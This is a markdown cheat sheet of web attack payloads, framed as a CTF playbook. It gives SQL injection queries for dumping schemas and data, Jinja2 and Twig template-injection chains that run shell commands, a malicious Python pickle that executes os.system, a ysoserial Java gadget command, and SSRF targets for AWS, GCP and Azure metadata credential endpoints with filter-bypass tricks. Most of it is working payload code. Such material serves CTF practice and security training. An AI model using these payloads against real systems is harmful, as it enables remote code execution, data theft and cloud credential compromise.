# Web Application Exploitation Master Playbook

This reference provides exact injection payloads, bypass methodologies, and exploitation chains for modern web CTF challenges.

## 1. SQL Injection (SQLi)
- **Union Extraction**:
  Determine columns: `' ORDER BY 1--`, `' ORDER BY 2--` ... until error.
  Data type test: `' UNION SELECT 'a',null,null--`
  Schema retrieval (PostgreSQL / MySQL):
  ```sql
  ' UNION SELECT 1,table_name,column_name FROM information_schema.columns WHERE table_schema=database()--
  ```
  SQLite:
  ```sql
  ' UNION SELECT 1,sql,3 FROM sqlite_master WHERE type='table'--
  ```
- **Blind Boolean / Time-Based Extraction**:
  Automate with binary search across character ASCII range [32, 126]:
  ```python
  payload = f"' OR ASCII(SUBSTRING((SELECT flag FROM secrets), {pos}, 1)) > {mid}--"
  ```

## 2. Server-Side Template Injection (SSTI)
- **Jinja2 (Python)**:
  Detection: `{{7*7}}` -> 49, `{{config}}`
  Exploitation (MRO traversal):
  ```jinja2
  {{ ''.__class__.__mro__[1].__subclasses__() }}
  ```
  Target `subprocess.Popen` or `os._wrap_close`:
  ```jinja2
  {{ ''.__class__.__mro__[1].__subclasses__()[133]('cat /flag',shell=True,stdout=-1).communicate()[0].strip() }}
  ```
  Filtered quotes/underscores bypass:
  ```jinja2
  {{ request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('cat /flag')|attr('read')() }}
  ```
- **Twig / PHP**:
  `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}`

## 3. Deserialization Exploits
- **PHP `unserialize()`**:
  Look for magic methods: `__destruct()`, `__wakeup()`, `__toString()`.
  POP (Property-Oriented Programming) chains: instantiate nested objects to redirect control flow.
- **Python `pickle`**:
  ```python
  import pickle, os, base64
  class Evil:
      def __reduce__(self):
          return (os.system, ('cat /flag > /tmp/flag',))
  payload = base64.b64encode(pickle.dumps(Evil())).decode()
  ```
- **Java Serialization**:
  Use `ysoserial` to generate gadgets: `java -jar ysoserial.jar CommonsCollections6 "cat /flag" | base64`.

## 4. Server-Side Request Forgery (SSRF)
- Cloud Metadata IPs:
  - AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  - GCP: `http://metadata.google.internal/computeMetadata/v1/` (Header `Metadata-Flavor: Google`)
  - Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`
- Filter Bypasses:
  - IP formats: `http://2130706433` (decimal for 127.0.0.1), `http://0x7f000001` (hex), `http://0/`
  - DNS Rebinding: `http://rbndr.us/...` alternating between benign IP and 127.0.0.1.
